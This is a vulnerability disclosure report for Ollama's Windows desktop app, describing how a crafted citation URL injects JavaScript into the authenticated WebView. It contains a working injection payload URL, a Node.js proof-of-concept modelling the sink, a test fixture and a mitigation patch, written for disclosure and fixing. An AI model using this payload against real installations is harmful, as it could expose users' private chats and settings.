# Windows desktop: crafted citation URL executes script in authenticated WebView

# Ollama Windows desktop: citation URL injection into the authenticated WebView

**Supporting files:** [ollama-windows-webview-report.zip](https://github.com/user-attachments/files/36779302/ollama-windows-webview-report.zip)

Contains the Markdown report, PoC script, Windows fixture, mitigation patch, C++ verification driver, and captured test results.

| Field | Details |
|---|---|
| Reported severity | **High**, subject to maintainer assessment and Windows runtime confirmation |
| Inspected release | **v0.40.25**; source fetched from this release tag |
| Component | Windows desktop UI, native WebView2 new-window handler |
| Weakness | CWE-94: code injection; CWE-79: script execution in an application web origin |
| Attacker-controlled input | An HTTP(S) URL ultimately displayed as a clickable citation |
| Required interaction | The user clicks the citation in the Windows desktop application |
| Entry point | `page_stack[cursor]` → citation `href` with `target="_blank"` |
| Execution sink | `webview2_com_handler::Invoke(ICoreWebView2*, ICoreWebView2NewWindowRequestedEventArgs*)` → `ExecuteScript` |
| Verification | Released source inspected; offline sink model executed; extracted C++ mitigation compiled and its generated JavaScript tested |
| Still unverified | End-to-end Windows delivery, exact WebView2 callback URI serialization, runtime access to protected application data |
| Release history | First affected version and a vendor-fixed release have not been established |

## 1. What happens

The Windows desktop application intercepts new-window links. It classifies a URL as internal if the **entire URL string** contains `localhost`, `127.0.0.1`, or `::1`. This does not verify the URL's origin.

For that branch, the native code copies the URL's path and everything after it into a single-quoted JavaScript string. It then executes the generated script in the **existing application WebView**. An apostrophe in the URL path can terminate that string and introduce a JavaScript statement.

If the controlled URL reaches the callback unchanged, the resulting script runs with the application's web-origin authority. The desktop page has a token cookie used by its chat and settings APIs, so the supported potential impact is access to private application data and authenticated application actions. No operating-system command execution, zero-click attack, or browser-engine memory-corruption exploit is claimed.

The local demonstration below confirms the JavaScript construction defect. It does **not** substitute for a Windows reproduction of the complete delivery path.

## 2. Entry point and prerequisites

The relevant entry is a **citation click in the Windows desktop UI**, not a direct request to a public inference API.

An attacker needs a controlled URL to appear in browser-tool state and then in a displayed citation. A publisher-controlled search result is one possible source, but indexing, tool selection, upstream normalization, and the model's decision to cite the page were not exercised. The local fixture deliberately injects the state at the renderer boundary to make that limitation explicit.

Required conditions:

1. The affected Windows desktop application is running.
2. A controlled HTTP(S) URL enters the visited page stack.
3. The response contains a citation selecting that page-stack entry.
4. The user activates the citation.
5. The relevant quote and JavaScript punctuation survive through the anchor and WebView2's `get_Uri` result.

The attacker does not need to know the desktop's local port or authentication token. The native handler uses the existing WebView as the execution target.

### Source-to-sink path

```text
External result URL
  → Browser.buildSearchResultsPage: Page.URL = result.URL
  → BrowserOpen.Execute: opened page is saved
  → Browser.savePage: PageStack append
  → browserToolResult.page_stack[cursor]
  → <a href={pageUrl} target="_blank">
  → user click
  → WebView2 NewWindowRequested: args->get_Uri
  → whole-string "localhost" check
  → raw URL suffix inserted into JavaScript
  → sender->ExecuteScript in the existing application page
```

The native code registers the new-window callback in [app/webview/webview.h:3258](https://github.com/ollama/ollama/blob/v0.40.25/app/webview/webview.h#L3256-L3260). Microsoft's API documentation identifies `get_Uri` as the requested new-window destination; it does not, by itself, establish how this payload is serialized on a particular installed runtime. [WebView2 event arguments](https://learn.microsoft.com/en-us/microsoft-edge/webview2/reference/win32/icorewebview2newwindowrequestedeventargs)

## 3. Relevant vulnerable code

All numbered source links below are pinned to **v0.40.25**. Excerpts are exact; omitted surrounding code is not replaced with invented behavior.

### 3.1 External URL enters the visited page stack

The search result URL is retained in the page object. [app/tools/browser.go:223–229](https://github.com/ollama/ollama/blob/v0.40.25/app/tools/browser.go#L223-L229)

```go
func (b *Browser) buildSearchResultsPage(result *WebSearchResult, linkIdx int) *responses.Page {
	page := &responses.Page{
		URL:       result.URL,
		Title:     result.Title,
		Links:     make(map[int]string),
		FetchedAt: time.Now(),
	}
```

An opened cached result is then saved. [app/tools/browser.go:551–559](https://github.com/ollama/ollama/blob/v0.40.25/app/tools/browser.go#L551-L559)

```go
	// Try to get id as string (URL) first
	if url, ok := args["id"].(string); ok {
		// Check if we already have this page cached
		if existingPage, ok := b.state.Data.URLToPage[url]; ok {
			// Use cached page
			b.savePage(existingPage)
			// Always update cursor to point to the newly added page
			cursor = len(b.state.Data.PageStack) - 1
			pageText, err := b.displayPage(existingPage, cursor, loc, numLines)
```

Saving the page appends its URL to the citation stack. [app/tools/browser.go:60–63](https://github.com/ollama/ollama/blob/v0.40.25/app/tools/browser.go#L60-L63)

```go
func (b *Browser) savePage(page *responses.Page) {
	b.state.Data.URLToPage[page.URL] = page
	b.state.Data.PageStack = append(b.state.Data.PageStack, page.URL)
}
```

There is a direct-URL guard for uncached URLs: `allowedDirectURL(ctx, url)`. This report does not claim it can be bypassed. The cached-result path above precedes that guard, and the numeric-link path saves the selected page at line 631. The URL still has to be selected/opened and cited. [app/tools/browser.go:552–631](https://github.com/ollama/ollama/blob/v0.40.25/app/tools/browser.go#L552-L631)

### 3.2 The citation renders the stored URL as a new-window link

The renderer chooses the URL by citation cursor. [StreamingMarkdownContent.tsx:247–249](https://github.com/ollama/ollama/blob/v0.40.25/app/ui/app/src/components/StreamingMarkdownContent.tsx#L247-L249)

```tsx
                const pageStack = browserToolResult?.page_stack;
                const hasValidPage = pageStack && cursor < pageStack.length;
                const pageUrl = hasValidPage ? pageStack[cursor] : null;
```

The link is accepted using a string-prefix check and opens a new window. [StreamingMarkdownContent.tsx:270–282](https://github.com/ollama/ollama/blob/v0.40.25/app/ui/app/src/components/StreamingMarkdownContent.tsx#L270-L282)

```tsx
                if (pageUrl && pageUrl.startsWith("http")) {
                  return (
                    <a
                      href={pageUrl}
                      target="_blank"
                      rel="noopener noreferrer"
                      className="inline-flex items-center hover:opacity-80 transition-opacity no-underline"
                      title={getPageTitle(pageUrl)}
                    >
                      {citationElement}
                    </a>
                  );
                }
```

The citation syntax used by the fixture, `【0†L1-L1】`, is parsed into an `ol-citation` node with cursor 0. [remarkCitationParser.ts:5–37](https://github.com/ollama/ollama/blob/v0.40.25/app/ui/app/src/utils/remarkCitationParser.ts#L5-L37)

### 3.3 The native handler confuses a URL substring with a trusted origin

[app/webview/webview.h:2952–2969](https://github.com/ollama/ollama/blob/v0.40.25/app/webview/webview.h#L2952-L2969)

```cpp
  HRESULT STDMETHODCALLTYPE Invoke(
    ICoreWebView2 *sender,
    ICoreWebView2NewWindowRequestedEventArgs *args) {
    
    LPWSTR uri;
    args->get_Uri(&uri);
    
    if (uri) {
        std::wstring wuri(uri);
        std::string uri_str = narrow_string(wuri);
        std::string uri_lower = uri_str;
        std::transform(uri_lower.begin(), uri_lower.end(), uri_lower.begin(), ::tolower);
        bool is_localhost = 
            uri_lower.find("localhost") != std::string::npos ||
            uri_lower.find("127.0.0.1") != std::string::npos ||
            uri_lower.find("::1") != std::string::npos;
        
        args->put_Handled(TRUE);
```

For example, `https://example.com/localhost/article` matches this check even though its host is `example.com`. A loopback word in a path, query, fragment, or unrelated hostname must not authorize internal handling.

### 3.4 The URL suffix becomes executable JavaScript

[app/webview/webview.h:2971–2986](https://github.com/ollama/ollama/blob/v0.40.25/app/webview/webview.h#L2971-L2986)

```cpp
        if (is_localhost) {
            std::string path = "/";
            size_t protocol_end = uri_str.find("://");
            if (protocol_end != std::string::npos) {
                size_t path_start = uri_str.find("/", protocol_end + 3);
                if (path_start != std::string::npos) {
                    path = uri_str.substr(path_start);
                }
            }
            
            std::string js = "history.pushState({}, '', '" + path + "'); window.dispatchEvent(new PopStateEvent('popstate'));";
            std::wstring wjs = widen_string(js);
            sender->ExecuteScript(wjs.c_str(), nullptr);
        } else {
            ShellExecuteW(nullptr, L"open", uri, nullptr, nullptr, SW_SHOWNORMAL);
        }
```

The source contains no JavaScript string serialization at the concatenation boundary. The extracted suffix is not restricted to a safe route identifier. `ExecuteScript` is called on `sender`, the requesting WebView, rather than on an untrusted external page.

### 3.5 The existing application page holds the authenticated session

The production UI URL uses the native application's selected loopback port. [app/cmd/app/webview.go:49–59](https://github.com/ollama/ollama/blob/v0.40.25/app/cmd/app/webview.go#L49-L59)

The initialization script installs the token cookie. [app/cmd/app/webview.go:96–98](https://github.com/ollama/ollama/blob/v0.40.25/app/cmd/app/webview.go#L96-L98)

```go
		// Set token cookie
		document.cookie = "token=` + w.token + `; path=/";
	`
```

The desktop API wrapper checks that cookie outside development mode. [app/ui/ui.go:212–226](https://github.com/ollama/ollama/blob/v0.40.25/app/ui/ui.go#L212-L226)

```go
			// Don't check for token in development mode
			if !s.Dev {
				cookie, err := r.Cookie("token")
				if err != nil {
					w.WriteHeader(http.StatusForbidden)
					json.NewEncoder(w).Encode(map[string]string{"error": "Token is required"})
					return
				}

				if cookie.Value != s.Token {
					w.WriteHeader(http.StatusForbidden)
					json.NewEncoder(w).Encode(map[string]string{"error": "Token is required"})
					return
				}
			}
```

Protected routes include stored chats and settings. [app/ui/ui.go:286–297](https://github.com/ollama/ollama/blob/v0.40.25/app/ui/ui.go#L286-L297)

```go
	// API routes - handle first to take precedence
	mux.Handle("GET /api/v1/chats", handle(s.listChats))
	mux.Handle("GET /api/v1/chat/{id}", handle(s.getChat))
	mux.Handle("POST /api/v1/chat/{id}", handle(s.chat))
	mux.Handle("DELETE /api/v1/chat/{id}", handle(s.deleteChat))
	mux.Handle("POST /api/v1/create-chat", handle(s.createChat))
	mux.Handle("PUT /api/v1/chat/{id}/rename", handle(s.renameChat))

	mux.Handle("GET /api/v1/inference-compute", handle(s.getInferenceCompute))
	mux.Handle("POST /api/v1/model/upstream", handle(s.modelUpstream))
	mux.Handle("GET /api/v1/settings", handle(s.getSettings))
	mux.Handle("POST /api/v1/settings", handle(s.settings))
```

This is the basis for the confidentiality and integrity impact assessment. The PoC does not call these APIs or inspect cookies.

## 4. Concrete payload and JavaScript expansion

Harmless marker payload:

```text
https://example.com/localhost/');window.__OLLAMA_POC__=1;confirm('OLLAMA_POC');//
```

The destination is deliberately an example domain. The offline script never connects to it.

The vulnerable construction produces:

```javascript
history.pushState({}, '', '/localhost/');window.__OLLAMA_POC__=1;confirm('OLLAMA_POC');//'); window.dispatchEvent(new PopStateEvent('popstate'));
```

The sequence is:

1. `/localhost/` satisfies the native substring check.
2. `'` closes the JavaScript string.
3. `);` completes the original `history.pushState` call with a same-origin relative path.
4. `window.__OLLAMA_POC__=1` records a harmless in-memory marker.
5. `confirm('OLLAMA_POC')` requests a visible confirmation.
6. `//` comments out the remaining generated statement.

The confirmation call is chosen because the inspected Windows code explicitly handles confirmation dialogs. The marker remains the authoritative check if dialogs are suppressed. [app/webview/webview.h:3025–3052](https://github.com/ollama/ollama/blob/v0.40.25/app/webview/webview.h#L3025-L3052)

Node's WHATWG URL serialization preserved this example's apostrophes in the observed local test. This is supporting evidence, **not** a measurement of WebView2's native event value. If Windows supplies `%27` instead of the required literal quote and nothing decodes it, this particular payload will not execute. The encoded-quote negative control below demonstrates that distinction.

## 5. Proof-of-concept script

Save the following as `poc/popup-sink-poc.cjs`.

It runs locally with Node.js and no third-party packages. It models the inspected C++ string construction, executes only fixed test strings against mocked browser objects, and tests an origin-aware, safely serialized reference policy. It does not start Ollama, fetch URLs, access tokens, read chats, or modify application data.

From the directory containing the `poc` folder:

```sh
node poc/popup-sink-poc.cjs
```

```javascript
#!/usr/bin/env node
"use strict";

// Offline regression model for the Windows popup handler in Ollama v0.40.25.
// Runs only the fixed test strings below in mocked browser objects.
// It does not launch Ollama, make requests, or access cookies/chats.
const assert = require("node:assert/strict");
const vm = require("node:vm");
const { execFileSync } = require("node:child_process");
const path = require("node:path");
const driver = process.argv[2] ? path.resolve(process.argv[2]) : null;

const APP_ORIGIN = "http://127.0.0.1:43123"; // Test origin, not a product default.
const PAYLOAD =
  "https://example.com/localhost/');window.__OLLAMA_POC__=1;confirm('OLLAMA_POC');//";

function vulnerableScript(uri) {
  const lower = uri.toLowerCase();
  if (!["localhost", "127.0.0.1", "::1"].some(s => lower.includes(s))) {
    return null; // The native handler takes its external-link branch.
  }
  let path = "/";
  const protocolEnd = uri.indexOf("://");
  if (protocolEnd !== -1) {
    const pathStart = uri.indexOf("/", protocolEnd + 3);
    if (pathStart !== -1) path = uri.slice(pathStart);
  }
  return "history.pushState({}, '', '" + path +
    "'); window.dispatchEvent(new PopStateEvent('popstate'));";
}

// Reference policy, not a compiled replacement for the Windows C++ code.
function fixedScript(uri, trustedOrigin) {
  let target;
  try { target = new URL(uri); } catch { return null; }
  if (!["http:", "https:"].includes(target.protocol) ||
      target.username || target.password ||
      target.origin !== trustedOrigin) return null;

  return "(() => {" +
    "const expected=" + JSON.stringify(trustedOrigin) + ";" +
    "const target=new URL(" + JSON.stringify(target.href) + ");" +
    "if(location.origin!==expected||target.origin!==expected||" +
    "target.username||target.password)return;" +
    "history.pushState({},'',target.href);" +
    "window.dispatchEvent(new PopStateEvent('popstate'));" +
    "})();";
}

function runScript(script) {
  const state = { marker: 0, confirms: [], navigations: [], events: [] };
  if (script === null) return state;
  const window = {
    __OLLAMA_POC__: 0,
    dispatchEvent(event) { state.events.push(event.type); }
  };
  const context = {
    window, URL,
    location: { origin: APP_ORIGIN },
    confirm(message) { state.confirms.push(message); return false; },
    history: {
      pushState(_state, _title, value) {
        const target = new URL(value, APP_ORIGIN + "/");
        if (target.origin !== APP_ORIGIN) throw new Error("Cross-origin pushState");
        state.navigations.push(target.href);
      }
    },
    PopStateEvent: class { constructor(type) { this.type = type; } }
  };
  vm.runInNewContext(script, context, { timeout: 1000 });
  state.marker = window.__OLLAMA_POC__;
  return state;
}

const cases = [
  ["crafted external path", PAYLOAD, true, false],
  ["ordinary external URL", "https://example.com/article", false, false],
  ["ordinary internal route", APP_ORIGIN + "/chat/test", false, true],
  ["internal path with quote", PAYLOAD.replace("https://example.com", APP_ORIGIN), true, true],
  ["different loopback port", PAYLOAD.replace("https://example.com", "http://127.0.0.1:43124"), true, false],
  ["localhost in hostname", PAYLOAD.replace("example.com", "localhost.example.com"), true, false],
  ["localhost in fragment", "https://example.com/article#localhost", false, false],
  ["localhost in query", "https://example.com/article?next=localhost", false, false],
  ["encoded apostrophe", PAYLOAD.replaceAll("'", "%27"), false, false],
  ["internal encoded quote", (APP_ORIGIN + "/chat/%27test"), false, true],
];

const normalized = new URL(PAYLOAD).href;
assert.equal(normalized, PAYLOAD);
console.log("Offline sink model only; Windows WebView2 is not exercised.");
console.log("Node:", process.version);
console.log("Input URL:", PAYLOAD);
console.log("WHATWG URL serialization:", normalized);
console.log("Vulnerable generated script:\n" + vulnerableScript(normalized));
console.log();

for (const [name, input, oldExecutes, fixedNavigates] of cases) {
  const uri = new URL(input).href;
  const before = runScript(vulnerableScript(uri));
  const after = runScript(fixedScript(uri, APP_ORIGIN));
  assert.equal(before.marker, oldExecutes ? 1 : 0, name + ": old marker");
  assert.equal(before.confirms.length, oldExecutes ? 1 : 0, name + ": old confirm");
  assert.equal(after.marker, 0, name + ": fixed marker");
  assert.equal(after.confirms.length, 0, name + ": fixed confirm");
  assert.equal(after.navigations.length, fixedNavigates ? 1 : 0, name + ": fixed navigation");
  assert.equal(after.events.length, fixedNavigates ? 1 : 0, name + ": fixed event");
  if (driver) {
    const generated = execFileSync(driver, [uri], { encoding: "utf8", timeout: 5000 });
    const actual = runScript(generated);
    assert.equal(actual.marker, 0, name + ": C++ mitigation marker");
    assert.equal(actual.confirms.length, 0, name + ": C++ mitigation confirm");
    assert.equal(actual.navigations.length, fixedNavigates ? 1 : 0, name + ": C++ mitigation navigation");
    assert.equal(actual.events.length, fixedNavigates ? 1 : 0, name + ": C++ mitigation event");
  }
  console.log("PASS " + JSON.stringify({
    case: name,
    vulnerableMarker: before.marker,
    fixedMarker: after.marker,
    fixedNavigates: after.navigations.length === 1
  }));
}
console.log("\nPASS: " + cases.length + " cases. No network or real application access.");
if (driver) console.log("PASS: compiled C++ mitigation generated safe scripts for all " + cases.length + " cases.");
```

### Observed result

The script was syntax-checked and executed with **Node.js v26.14.0**. All **10 cases passed**. The crafted external URL set the marker in the vulnerable model; the fixed model left the marker unset. Ordinary internal navigation remained possible.

Representative lines from the captured local run:

```text
PASS {"case":"crafted external path","vulnerableMarker":1,"fixedMarker":0,"fixedNavigates":false}
PASS {"case":"ordinary internal route","vulnerableMarker":0,"fixedMarker":0,"fixedNavigates":true}
PASS {"case":"internal path with quote","vulnerableMarker":1,"fixedMarker":0,"fixedNavigates":true}
PASS {"case":"encoded apostrophe","vulnerableMarker":0,"fixedMarker":0,"fixedNavigates":false}
```

The model proves that the emitted string has executable attacker-controlled syntax. It does not prove delivery through an installed Windows application, nor does its mock `history` object reproduce all browser behavior.

## 6. Windows entry-point fixture and remaining runtime check

Save this as `poc/CitationPoC.tsx`. It uses the actual citation component and should be mounted temporarily in a test route in an **isolated Windows desktop development build**, with synthetic data.

```tsx
import StreamingMarkdownContent from "@/components/StreamingMarkdownContent";

// Mount this component in a temporary test route in an isolated Windows
// desktop development build. It bypasses search-result delivery on purpose.
// A normal browser tab cannot test the native Ollama WebView2 callback.
const payload =
  "https://example.com/localhost/');window.__OLLAMA_POC__=1;confirm('OLLAMA_POC');//";

export default function CitationPoC() {
  return (
    <main>
      <h1>Local citation regression fixture</h1>
      <p>Click citation 0. A vulnerable Windows callback can set the marker
        and show an OLLAMA_POC confirmation. No data is read or sent.</p>
      <StreamingMarkdownContent
        content={"Test citation: 【0†L1-L1】\n\nControl citation: 【1†L1-L1】"}
        isStreaming={false}
        browserToolResult={{
          page_stack: [payload, "https://example.com/article"],
        }}
      />
    </main>
  );
}
```

Procedure:

1. Build the Windows **desktop UI application** from the inspected source using its development prerequisites. A backend-only `ollama serve` process does not exercise this callback.
2. Mount this component in a temporary UI test route. It supplies the renderer state directly; it does not test search indexing or upstream tool behavior.
3. Before clicking, verify `window.__OLLAMA_POC__` is absent. Use the application WebView's developer tools, not an unrelated browser tab.
4. Set a native debugger breakpoint at the `NewWindowRequested` handler. Click citation **0**.
5. Record the exact `get_Uri` value, the source WebView URL, and the generated JavaScript. Confirm the literal apostrophe survives. Do not collect cookies or private chat data.
6. Continue. A vulnerable runtime is expected to set `window.__OLLAMA_POC__ === 1` in the **original application page** and request an `OLLAMA_POC` confirmation.
7. Reload the fixture and click citation **1**. It should not set the marker. Repeat citation 0 with all apostrophes percent-encoded as a negative control.
8. Repeat against the mitigation. The marker must remain absent; internal navigation should still work.

**These Windows steps have not been executed.** A development build also disables the production API token check, so it can demonstrate callback execution but cannot alone validate production authentication impact. Use an isolated production-mode test profile if that additional confirmation is required.

Cleanup: remove the temporary test route and component, close the test WebView, and discard the synthetic test profile. The marker itself exists only in the page's memory. The PoC changes browser history in the test page.

## 7. Proposed fix

### 7.1 Immediate, source-compatible mitigation for the injection sink

Replace the raw path extraction and single-quoted concatenation in the internal branch with this block:

```cpp
        if (is_localhost) {
            // Treat the complete URI as data, then check the parsed origin.
            // json_escape(..., true) returns a quoted JSON string.
            std::string js =
                "(() => {"
                "  const target = new URL(" + json_escape(uri_str, true) + ");"
                "  if ((target.protocol !== 'http:' && target.protocol !== 'https:') ||"
                "      target.origin !== location.origin ||"
                "      target.username || target.password) return;"
                "  history.pushState({}, '', target.href);"
                "  window.dispatchEvent(new PopStateEvent('popstate'));"
                "})();";
            std::wstring wjs = widen_string(js);
            sender->ExecuteScript(wjs.c_str(), nullptr);
        }
```

The existing `webview::detail::json_escape` helper emits a quoted JSON string. It is already present in the same header. Using it for the **complete URI** prevents input from changing JavaScript syntax; constructing a `URL` then compares the parsed scheme/host/effective-port origin and rejects embedded credentials. Using `target.href` also avoids treating a path beginning with `//` as a different origin. [Existing JSON helper, app/webview/webview.h:648–718](https://github.com/ollama/ollama/blob/v0.40.25/app/webview/webview.h#L648-L718)

The corresponding patch was checked with `git apply --check` against the local source and **has not been applied**. An inline version is provided in Appendix B.

This is an **immediate mitigation**, not a complete native navigation redesign:

- It retains the outer substring-based dispatch. External URLs containing a loopback word will now be ignored by the script instead of opening in the system browser.
- It compares with the current document origin. Complete native handling should also verify the current document against the application's configured, trusted origin.
- The separate `NavigationStarting` handler still uses substring checks and must be corrected consistently.

### 7.2 Complete navigation policy for the production fix

For both new-window and same-window navigation, implement one shared native policy:

1. Obtain the trusted application origin from native startup configuration — including the actual scheme, exact hostname, and selected port. Do not learn it from a clicked URL.
2. Parse and validate the requested URL using a proper URL parser. Compare complete origins; reject invalid URLs and embedded credentials. A string containing `localhost` is never sufficient.
3. Before passing data or script into the WebView, confirm that its current source is still the trusted application origin.
4. For an internal destination, send a structured navigation message, preferably `PostWebMessageAsJson`, to a fixed frontend handler. If JavaScript generation is retained, serialize every value as in the mitigation above.
5. For permitted external HTTP(S) destinations, cancel in-WebView navigation and use the system browser. Explicitly reject unsupported schemes.
6. Apply the same rule in `NavigationStarting`, including redirects, so a different document cannot inherit application initialization or native integration privileges.

The adjacent handler requiring the same origin policy is [app/webview/webview.h:2994–3022](https://github.com/ollama/ollama/blob/v0.40.25/app/webview/webview.h#L2994-L3022). Microsoft recommends checking the WebView document origin before native interactions and using structured JSON messages to avoid script-encoding mistakes. [Microsoft WebView2 security guidance](https://learn.microsoft.com/en-us/microsoft-edge/webview2/concepts/security)

Setting a cookie to `HttpOnly` alone is not a fix: script running in the trusted origin can still issue requests carrying that cookie. Likewise, `rel="noopener noreferrer"` and HTML sanitization do not protect this later native string-construction boundary.

### 7.3 Mitigation verification that was actually performed

A small `mitigation-driver.cpp` contained the actual JSON-escaping helper extracted from the inspected header and the proposed C++ script-building block. It was compiled as **C++14**. Its generated scripts were then executed against the same 10 offline regression cases; all passed. Appendix A reconstructs that driver from the inspected source without needing an attachment.

After creating the driver, repeat from the repository root on a host with Node.js and a C++ compiler:

```sh
clang++ -std=c++14 -Wall -Wextra -pedantic poc/mitigation-driver.cpp -o poc/mitigation-driver
node poc/popup-sink-poc.cjs ./poc/mitigation-driver
```

Observed final line from the local test:

```text
PASS: compiled C++ mitigation generated safe scripts for all 10 cases.
```

This validates the escaping and generated-JavaScript behavior. It does **not** establish that the full Windows application compiles with the change or that native event handling, external-link routing, and the UI work correctly after integration.

## Appendix A: recreate the C++ verification driver

Run this helper from a disposable v0.40.25 source checkout. It reads the original header and creates only `poc/mitigation-driver.cpp`; it does not patch Ollama. Save the Node.js PoC from section 5 alongside it.

```python
from pathlib import Path

source = Path("app/webview/webview.h").read_text(encoding="utf-8")
license_text = source[:source.index("*/") + 2]
helper = source[
    source.index("constexpr bool is_json_special_char("):
    source.index("inline int json_unescape(")
]
builder = r'''
            // Treat the complete URI as data, then check the parsed origin.
            // json_escape(..., true) returns a quoted JSON string.
            std::string js =
                "(() => {"
                "  const target = new URL(" + json_escape(uri_str, true) + ");"
                "  if ((target.protocol !== 'http:' && target.protocol !== 'https:') ||"
                "      target.origin !== location.origin ||"
                "      target.username || target.password) return;"
                "  history.pushState({}, '', target.href);"
                "  window.dispatchEvent(new PopStateEvent('popstate'));"
                "})();";
'''
program = (
    license_text + "\n#include <cassert>\n#include <iostream>\n#include <string>\n"
    + helper
    + "\nint main(int argc, char** argv) {\n"
    + "  if (argc != 2) return 2;\n"
    + "  std::string uri_str = argv[1];\n"
    + builder
    + "  std::cout << js << '\\n';\n}\n"
)
Path("poc").mkdir(exist_ok=True)
Path("poc/mitigation-driver.cpp").write_text(program, encoding="utf-8")
```

## Appendix B: proposed mitigation patch

This changes only the script construction in the Windows popup branch. The complete native origin policy described in section 7.2 is still required.

```diff
--- a/app/webview/webview.h
+++ b/app/webview/webview.h
@@ -2971,14 +2971,15 @@
         if (is_localhost) {
-            std::string path = "/";
-            size_t protocol_end = uri_str.find("://");
-            if (protocol_end != std::string::npos) {
-                size_t path_start = uri_str.find("/", protocol_end + 3);
-                if (path_start != std::string::npos) {
-                    path = uri_str.substr(path_start);
-                }
-            }
-            
-            std::string js = "history.pushState({}, '', '" + path + "'); window.dispatchEvent(new PopStateEvent('popstate'));";
+            // Treat the complete URI as data, then check the parsed origin.
+            // json_escape(..., true) returns a quoted JSON string.
+            std::string js =
+                "(() => {"
+                "  const target = new URL(" + json_escape(uri_str, true) + ");"
+                "  if ((target.protocol !== 'http:' && target.protocol !== 'https:') ||"
+                "      target.origin !== location.origin ||"
+                "      target.username || target.password) return;"
+                "  history.pushState({}, '', target.href);"
+                "  window.dispatchEvent(new PopStateEvent('popstate'));"
+                "})();";
             std::wstring wjs = widen_string(js);
             sender->ExecuteScript(wjs.c_str(), nullptr);
         } else {
```


---

## Fix status and upstream references (2026-12-31)

- **Status:** Related architectural change merged to upstream `main`; no confirmed targeted remediation or fixed stable release yet.
- [Ollama PR #20729](https://github.com/ollama/ollama/pull/20729) — opened 2026-12-21, merged 2026-12-30. The desktop redesign removed the relevant WebView implementation. The PR predates the report; this does not establish that it was a response to the disclosure.
- [Merge commit](https://github.com/ollama/ollama/commit/213dce9551b99ccf679f8b31fb5c095c3a46ae50).
- [Latest stable release v0.40.26](https://github.com/ollama/ollama/releases/tag/v0.40.26) — published 2026-12-24; does not contain the redesign ([commit comparison](https://github.com/ollama/ollama/compare/213dce9551b99ccf679f8b31fb5c095c3a46ae50...v0.40.26)).
- Advisory remains private and in triage; no CVE or maintainer confirmation.
